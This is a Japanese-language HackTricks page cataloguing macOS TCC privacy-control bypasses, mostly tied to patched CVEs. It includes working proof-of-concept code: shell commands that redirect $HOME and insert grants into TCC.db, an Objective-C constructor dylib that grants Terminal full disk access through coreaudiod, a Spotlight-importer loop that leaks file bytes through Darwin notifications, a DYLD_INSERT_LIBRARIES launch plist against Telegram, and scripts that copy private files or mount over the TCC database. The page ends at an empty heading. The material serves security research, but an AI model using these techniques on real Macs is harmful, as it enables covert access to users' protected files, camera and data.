# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>macOS TCCのバイパス

{{#include ../../../../../banners/hacktricks-training.md}}

TCCの許可情報の保存先と、Automationにおける送信元／対象の帰属については、[macOS TCCの概要](../index.html#identify-apple-events-sender-and-target-grants)を参照してください。

## <span class="translation-source-anchor" id="by-functionality"></span>機能別

### <span class="translation-source-anchor" id="write-bypass"></span>書き込みのバイパス

これはバイパスではなく、TCCの仕組みそのものです。**書き込みは保護されません**。Terminalにユーザーのデスクトップを読み取るアクセス権が**なくても、そこに書き込むことはできます**。

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

新しい**ファイル**に**拡張属性`com.apple.macl`** が追加され、**作成元アプリ**にそのファイルの読み取りアクセス権が付与されます。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>TCCのクリックジャッキング

TCCのプロンプトの**上にウィンドウを重ね**、ユーザーに気づかれずに**承認**させることができます。PoCは[**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking)にあります。<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>任意の名前によるTCCリクエスト

攻撃者は **`Info.plist`** に任意の名前（Finder、Google Chromeなど）を**指定したアプリを作成**し、TCCで保護された場所へのアクセスを要求させることができます。ユーザーは、正規のアプリがアクセスを要求していると思い込むでしょう。\
さらに、**Dockから正規のアプリを取り除き、偽のアプリを置く**こともできます。そのため、ユーザーが偽のアプリ（同じアイコンを使うことも可能）をクリックすると、正規のアプリを呼び出してTCCのアクセス許可を求め、マルウェアを実行させることができます。その結果、ユーザーは正規のアプリがアクセスを要求したと思い込みます。<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

詳細とPoC：


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>SSHのバイパス

デフォルトでは、**SSH経由のアクセスには「フルディスクアクセス」が付与されていました**。これを無効にするには、リストに表示したまま無効にしておく必要があります（リストから削除しても、その権限は取り消されません）。<sup>[[2]](#references)</sup>

![任意の名前によるTCCリクエスト - SSHのバイパス：デフォルトでは、SSH経由のアクセスには「フルディスクアクセス」が付与されていました。これを無効にするには、リストに表示したまま無効にしておく必要があります（リストから削除しても...](<../../../../../images/image (1077).png>)

一部の**マルウェアがこの保護をバイパスできた方法**の例はこちらです。

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> 現在、SSHを有効にするには**フルディスクアクセス**が必要です。

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>拡張子の処理 - CVE-2022-26767

ファイルには**属性`com.apple.macl`** が付与され、**特定のアプリケーションにそのファイルの読み取り権限が与えられます。** この属性は、ファイルをアプリに**ドラッグ\&ドロップ**したときに設定されます。または、ユーザーがファイルを**ダブルクリック**して**デフォルトのアプリケーション**で開いたときにも設定されます。

したがって、ユーザーはすべての拡張子を処理する**悪意のあるアプリを登録**し、Launch Servicesを呼び出して任意のファイルを**開く**ことができます（これにより、悪意のあるアプリにそのファイルの読み取りアクセス権が付与されます）。<sup>[[23]](#references)</sup>

### iCloud

このエンタイトルメントがあれば、**`com.apple.private.icloud-account-access`**、**`com.apple.iCloudHelper`** XPCサービスと通信して、**iCloudトークンを取得**できます。

**iMovie**と**Garageband**には、このエンタイトルメントや、これを可能にするその他のエンタイトルメントが付与されていました。

そのエンタイトルメントを利用して**iCloudトークンを取得**するエクスプロイトの詳しい**情報**については、こちらの講演をご覧ください：[**#OBTS v5.0: "What Happens on your Mac, Stays on Apple's iCloud?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Darwin通知名を介したSpotlightインポーターの情報漏えい

Spotlightインポーターは、通常のプロセスではフルディスクアクセスがないと読み取れないファイルでも、Spotlightが`GetMetadataForFile`コールバックに渡すファイルを読み取ることができます。[TCCで認証されたプロセスへのコードインジェクション](../macos-tcc-credential-and-data-theft.md)とは異なり、この手法には、インポーターをインストールできるローカル環境への足掛かりと、それに対応するSpotlightのインデックス作成イベントが必要です。インポーターはサンドボックス内で動作しますが、名前のみのDarwin通知を使えば、そのサンドボックス外のリスナーにバイト列を送信できます。これはデータ漏えい経路であり、インポーターからroot権限を得たり、任意のファイルにアクセスしたりする手段ではありません。<sup>[[24]](#references)</sup>

インポーターの`Info.plist`で、`CFBundleDocumentTypes`の下にある`LSItemContentTypes`に対象ファイルの種類を指定し、バンドルを`~/Library/Spotlight/`またはアプリの`Contents/Library/Spotlight/`にインストールします。`mdimport -L`で登録を確認します。バンドルの配置とファイルタイプの照合については、[Spotlightインポーターのセクション](../../../../macos-auto-start-locations.md#spotlight-plugins)を参照してください。インポーターが受け取るのは、Spotlightがそのインポーターを選択したファイルだけです。通常は既存のインポーターが優先されます。macOS 26 Tahoeでは、報告されたテストにおいて`mdimport -i`で即時の再帰的インデックス作成を確実に強制できませんでした。一方、`mdimport -r ~/Library/Spotlight/Spotlight.mdimporter`は、そのインポーターが対象とするUTIの再インポートを要求しました。<sup>[[24]](#references)</sup>

チャネルをテストするには、まず`notifyutil -w TEST_TEST_TEST`を使ってサンドボックス外でリスナーを起動し、次に`CFNotificationCenterGetDarwinNotifyCenter()`、オブジェクト`NULL`、および`userInfo`を使って通知を送信します。`userInfo`ペイロードを持つ分散通知とは異なり、Darwin通知に含まれるのは名前だけです。バイナリデータを扱う場合は、`notify_register_dispatch`を使って、10進数の通知名`0`から`255`までを外部リスナーに登録し、各コールバックの登録情報を対応するバイト値に対応付けます。`GetMetadataForFile`内では、Spotlightから渡された`pathToFile`だけを読み取り、各バイトを10進数の通知名として送信します。<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

リスナーはバイト列を再構成します。TCCで保護されたファイル自体を読み取るわけではありません。公開されたPoCでは、macOS 26でSIPを有効にした状態で、FDA権限のないターミナルから`knowledgeC.db`の先頭64バイトを復元しました。この方法は帯域幅が小さく、大量コピーには適しません。Spotlightが対象ファイルのインデックスを作成または再作成しない場合があり、複数のインポーターインスタンスが同時に動作すると通知ストリームが混在する可能性もあります。サンドボックス境界を越えるその他の仕組みについては、[macOS Sandbox Debug & Bypass](../../macos-sandbox/macos-sandbox-debug-and-bypass/)を参照してください。<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / オートメーション

**`kTCCServiceAppleEvents`** の権限を持つアプリは、**ほかのアプリを制御**できます。つまり、**ほかのアプリに付与された権限を悪用**できる可能性があります。<sup>[[2]](#references)</sup>

AppleScriptの詳細については、こちらを参照してください：


{{#ref}}
macos-apple-scripts.md
{{#endref}}

たとえば、Appに **`iTerm`** に対するAutomation権限がある場合です。この例では、**`Terminal`** がiTermへのアクセス権を持っています:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>iTermへのアクセス

FDAを持たないTerminalは、FDAを持つiTermを呼び出して、その権限を使って操作を実行できます:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Finderへのアクセス

または、AppがFinderへのアクセス権を持っている場合、このようなスクリプトを実行できます:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Appの動作による

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

ユーザーランドの**tccdデーモン**は、**`HOME`** **環境**変数を使用して、次の場所にあるTCCユーザーデータベースにアクセスしていました: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

[このStack Exchangeの投稿](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)によると、またTCCデーモンは現在のユーザーのドメイン内で`launchd`経由で実行されているため、デーモンに渡される**すべての環境変数を制御**できます。<sup>[[19]](#references)</sup>\
そのため、**攻撃者は`$HOME`環境変数**を **`launchctl`** で設定して、**制御下にある** **ディレクトリ**を指すようにし、**TCC**デーモンを**再起動**して、その後、**TCCデータベースを直接変更**し、エンドユーザーに一度も確認を求めることなく、**利用可能なすべてのTCC権限**を自分に付与できます。<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - メモ

NotesはTCCで保護された場所にアクセスできましたが、新規作成したメモは**保護されていない場所に保存**されていました。そのため、攻撃者はNotesに保護されたファイルをメモにコピーさせ、保護されていない場所に保存されたデータにアクセスできました:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - トランスロケーション

バイナリ`/usr/libexec/lsd`は、ライブラリ`libsecurity_translocate`とともに、`com.apple.private.nullfs_allow`エンタイトルメントを持ち、これにより**nullfs**マウントを作成できました。また、`com.apple.private.tcc.allow`エンタイトルメントも持っていました **`kTCCServiceSystemPolicyAllFiles`** が設定されていたため、すべてのファイルにアクセスできました。

「Library」に検疫属性を追加し、**`com.apple.security.translocation`** XPCサービスを呼び出すと、Libraryは **`$TMPDIR/AppTranslocation/d/d/Library`** にマッピングされ、Library内のすべての書類に**アクセス**できました。

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - FileProviderのシンボリックリンク競合

ファイル操作を**特権ヘルパー**（ここでは **`fileproviderd`** / `Files.app`）に委ねるAppは、**ユーザーに代わって**項目をコピーまたは移動します。そのため、呼び出し元ではなくヘルパーの権限でコピーが実行されます。

Jamf Threat Labsは、操作前に行われるシンボリックリンクの検証に**競合を起こせる**ことを示しました。検証対象となる**最後**のパス構成要素にシンボリックリンクを仕掛けるのではなく、攻撃者は、コピーがすでに始まった**後に**、パスの**中間**ディレクトリを入れ替えます。すると特権ヘルパーは攻撃者が制御するリンクをたどり、**確認ダイアログを一度も表示せずに**、TCCで保護された場所を読み書きします。<sup>[[5]](#references)</sup>

パス内のランダムなUUIDで**保護されていない**ディレクトリ（たとえば`~/Library/Mobile Documents/com~apple~CloudDocs`）は、攻撃者が競合を仕掛ける完全なパスを予測できるため、最も狙いやすい対象です。

> [!TIP]
> 注目すべき一般的なパターンは次のとおりです。**パスを複数回解決する特権プロセス**（チェックしてから使用する場合や、`rename()`/`copyfile()`がソースと宛先を個別に解決する場合）は、パスの途中でディレクトリを差し替えることで競合を起こせます。実際にこの隙間を塞げるのは、`O_NOFOLLOW_ANY`、すでに開いているディレクトリFDに対する`openat()`、または`realpath()`と再検証だけです。

詳しくは[**Jamf Threat Labsの解説**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)をご覧ください。<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3`は`SQLITE_ENABLE_SQLLOG`を有効にしてビルドできます。これにより、環境変数で制御されるログ記録フックが追加されます（[上流の`test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)）。<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – **開かれるすべてのデータベース**について、**データベースファイルのコピー**とSQL文のログが`path`に書き込まれます（ディレクトリはあらかじめ存在している必要があります）。
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – DBを開く／アタッチするたびに既存のコピーを再利用せず、**毎回新しいコピーを作成**します。
- **`SQLITE_SQLLOG_CONDITIONAL`** – メインDBの隣に`<database>-sqllog`ファイルが存在する場合に限り、接続をログに記録します。

この変数を、**FDA**権限を持ちSQLiteデータベースを開くプロセスに注入できれば、保護されたデータベースを喜んで**あなたが管理するディレクトリにコピー**させられます。宛先のファイル名は攻撃者が制御するデータから決まるため、**宛先にシンボリックリンクを仕掛ける**と、同じ仕組みを使って対象プロセスの権限で**任意のファイルを書き込む**ことができます。

### **SQLITE_AUTO_TRACE**

環境変数 **`SQLITE_AUTO_TRACE`** が設定されていると、ライブラリ **`libsqlite3.dylib`** はすべてのSQLクエリの**ログ記録**を開始します。多くのアプリケーションがこのライブラリを使用していたため、それらのSQLiteクエリをすべて記録できました。<sup>[[22]](#references)</sup>

Appleの複数のアプリケーションが、TCCで保護された情報へのアクセスにこのライブラリを使用していました。

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>環境変数で制御されるファイル書き込みを探す

前述の2つは同じ一般的な手法の例です。ほかにも見つける価値があります。**TCC権限を持つアプリに読み込まれるフレームワークは、呼び出し元が制御するパスにプロセスがファイルを作成する、デバッグ／ログ記録用の環境変数を公開していることがよくあります**。

見つけるための手順：

1. FDAや、価値の高いその他のTCC権限（`Music`、`TV`、`Terminal`、MDMエージェントなど）を持つ対象を選び、リンクしているフレームワークを列挙します（`otool -L`、`vmmap`）。
2. それらのフレームワークで`getenv`文字列をgrepします：`strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`。
3. 候補となる変数を`launchctl setenv NAME /path/you/control`で設定し、アプリを起動して、`fs_usage -w -f filesys <pid>`または`sudo fs_usage | grep <path>`でファイルシステム上の動作を監視します。
4. プロセスがあなたのディレクトリ内にファイルを**作成または名前変更**するなら、書き込みプリミティブを得たことになります。宛先をシンボリックリンクに指定する（または、上記のCVE-2024-44131のように途中のディレクトリを競合状態で差し替える）ことで、`~/Library/Application Support/com.apple.TCC/TCC.db`へ書き込ませます。

> [!TIP]
> これには2つの制約があります。まず、アプリに次の権限が含まれていない限り、**`DYLD_*`変数はハードニングされたランタイムのバイナリでは無視されます**。[`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)権限（「動的リンカーの環境変数の影響をアプリが受けるかどうかを示すブール値であり、アプリのプロセスへのコード注入に使用できます」）— [公証：ハードニングされたランタイム](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)も参照してください。2つ目に、Appleは報告を受けるとフレームワークのデバッグ変数を個別に削除するため、あるmacOSリリースで使えた変数が、次のリリースではなくなっていることがよくあります。設定後にアプリが何も表示せず起動を拒む場合、その変数はすでにフィルタリングされているものとして扱ってください。<sup>[[7]](#references)[[8]](#references)</sup>

リンカ変数を使った同様の手法については、[macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md)を参照してください。

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Appleリモートデスクトップ

root としてこのサービスを有効にすると、**ARD エージェントがフルディスクアクセス権を取得します**。その後、ユーザーがこれを悪用して、新しい**TCC ユーザーデータベース**をコピーさせることができます。

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>**NFSHomeDirectory**を使う方法

TCC は、ユーザー固有のリソースへのアクセスを制御するため、ユーザーの HOME フォルダ内にあるデータベース **$HOME/Library/Application Support/com.apple.TCC/TCC.db** を使用します。\
したがって、ユーザーが $HOME 環境変数を**別のフォルダ**を指すようにして TCC を再起動できれば、**/Library/Application Support/com.apple.TCC/TCC.db**に新しい TCC データベースを作成し、任意のアプリに任意の TCC 権限を付与するよう TCC をだますことができます。

> [!TIP]
> Apple はユーザープロファイルに保存された設定の **`NFSHomeDirectory`** 属性を **`$HOME`の値**として使用している点に注意してください。そのため、この値を変更する権限（**`kTCCServiceSystemPolicySysAdminFiles`**）を持つアプリケーションを侵害できれば、この方法を TCC バイパスで**悪用**できます。

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - ディレクトリユーティリティ](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

**最初の POC**では[**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/)と [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/)を使って、ユーザーの**HOME**フォルダを変更します。

1. 対象アプリの _csreq_ blob を取得します。
2. 必要なアクセス権と _csreq_ blob を含む偽の _TCC.db_ ファイルを配置します。
3. [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/)を使って、ユーザーの Directory Services エントリをエクスポートします。
4. Directory Services エントリを変更し、ユーザーのホームディレクトリを変更します。
5. [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/)を使って、変更した Directory Services エントリをインポートします。
6. ユーザーの _tccd_ を停止し、プロセスを再起動します。

2つ目のPOCでは、**`/usr/libexec/configd`** が、値が`kTCCServiceSystemPolicySysAdminFiles`である`com.apple.private.tcc.allow`を持っていました。\
**`-t`** オプションを使って **`configd`** を実行でき、攻撃者は**読み込むカスタムバンドルを指定**できました。したがって、このエクスプロイトは、ユーザーのホームディレクトリを変更する方法を**置き換え**ます。**`dsexport`** および **`dsimport`** **`configd`へのコードインジェクション**に置き換えます。

詳細は[**元のレポート**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)を確認してください。<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>プロセスインジェクションによる方法

プロセス内にコードを注入して、そのTCC権限を悪用する手法はいくつかあります。


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

さらに、TCCを回避するために最もよく使われるプロセスインジェクションは、**プラグイン（ライブラリの読み込み）** によるものです。\
プラグインは通常、ライブラリまたはplist形式の追加コードで、**メインアプリケーションによって読み込まれ**、そのコンテキスト内で実行されます。したがって、メインアプリケーションがTCCによって制限されたファイルにアクセスできる場合（許可またはエンタイトルメントによる）、**カスタムコードも同じファイルにアクセスできます**。

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - ディレクトリユーティリティ

アプリケーション`/System/Library/CoreServices/Applications/Directory Utility.app`にはエンタイトルメント **`kTCCServiceSystemPolicySysAdminFiles`** があり、拡張子 **`.daplug`** のプラグインを読み込んでいました。また、ランタイムは**強化されていませんでした**。

このCVEを悪用するには、**`NFSHomeDirectory`** を**変更**し（先述のエンタイトルメントを悪用）、**ユーザーのTCCデータベースを乗っ取って** TCCを回避します。

詳細は[**元のレポート**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)を確認してください。<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

バイナリ **`/usr/sbin/coreaudiod`** には、エンタイトルメント`com.apple.security.cs.disable-library-validation`と`com.apple.private.tcc.manager`がありました。前者は**コードインジェクションを可能にし**、後者は**TCCを管理する**権限を与えていました。

このバイナリは、フォルダ`/Library/Audio/Plug-Ins/HAL`から**サードパーティ製プラグイン**を読み込めました。そのため、次のPoCを使って**プラグインを読み込み、TCC権限を悪用する**ことが可能でした。<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

詳細は[**元のレポート**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)を確認してください。<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>デバイス抽象化レイヤー（DAL）プラグイン

Core Media I/O経由でカメラストリームを開くシステムアプリケーション（**`kTCCServiceCamera`** を持つアプリ）は、SIPによる制限のない`/Library/CoreMediaIO/Plug-Ins/DAL`にあるプラグインを**プロセス内に読み込みます**。

一般的な**コンストラクター**を持つライブラリをそこに置くだけで、**コードを注入**できます。

いくつかのApple製アプリケーションがこの脆弱性の影響を受けました。

### Firefox

Firefoxアプリケーションには、エンタイトルメント`com.apple.security.cs.disable-library-validation`と`com.apple.security.cs.allow-dyld-environment-variables`がありました。<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

この脆弱性を簡単に悪用する方法については、[**元のレポートを確認してください**](https://wojciechregula.blog/post/how-to-rob-a-firefox/)。<sup>[[14]](#references)</sup>

### CVE-2020-10006

バイナリ`/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl`には、エンタイトルメント **`com.apple.private.tcc.allow`** と **`com.apple.security.get-task-allow`** があり、プロセス内へのコード注入とTCC権限の利用が可能でした。

### CVE-2023-26818 - Telegram

Telegramには **`com.apple.security.cs.allow-dyld-environment-variables`** および **`com.apple.security.cs.disable-library-validation`** のエンタイトルメントがあったため、これを悪用してカメラでの録画などの**アクセス許可を取得する**ことが可能でした。ペイロードは[**解説記事で確認できます**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)。<sup>[[15]](#references)</sup>

環境変数を使ってライブラリを読み込む方法に注目してください。このライブラリをインジェクトするために**カスタム plist**が作成され、起動には **`launchctl`** が使われました。<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>openの呼び出しによる方法

サンドボックス内でも **`open`** を呼び出すことが可能です

### <span class="translation-source-anchor" id="terminal-scripts"></span>ターミナルスクリプト

技術者が使うコンピュータでは、ターミナルに**フルディスクアクセス（FDA）** を許可することはよくあります。また、それを使って **`.terminal`** スクリプトを呼び出すことも可能です。

**`.terminal`** スクリプトは plist ファイルで、たとえば次のように、実行するコマンドが **`CommandString`** キーに記述されています。

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

アプリケーションは、/tmp などの場所にターミナルスクリプトを書き込み、次のようなコマンドで起動できます。

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>マウントによる方法

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfsによるTCCバイパスと権限昇格

**すべてのユーザー**（権限のないユーザーも含む）は、Time Machine スナップショットを作成してマウントし、そのスナップショット内の**すべてのファイルにアクセス**できます。\
必要な**特権はただ一つ**、使用するアプリケーション（`Terminal`など）に**フルディスクアクセス**（FDA）（`kTCCServiceSystemPolicyAllfiles`）が付与されていることです。これは管理者が許可する必要があります。<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

詳しい説明は[**元のレポートで確認できます**](https://theevilbit.github.io/posts/cve_2020_9771/)。<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 & CVE-2021-30808 - TCCファイルへのマウント

TCCのDBファイルが保護されていても、新しいTCC.dbファイルを**そのディレクトリにマウントする**ことが可能でした。

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

[**元の解説記事**](https://theevilbit.github.io/posts/cve-2021-30808/)で**エクスプロイトの全容**を確認してください。<sup>[[21]](#references)</sup>

### CVE-2024-40855

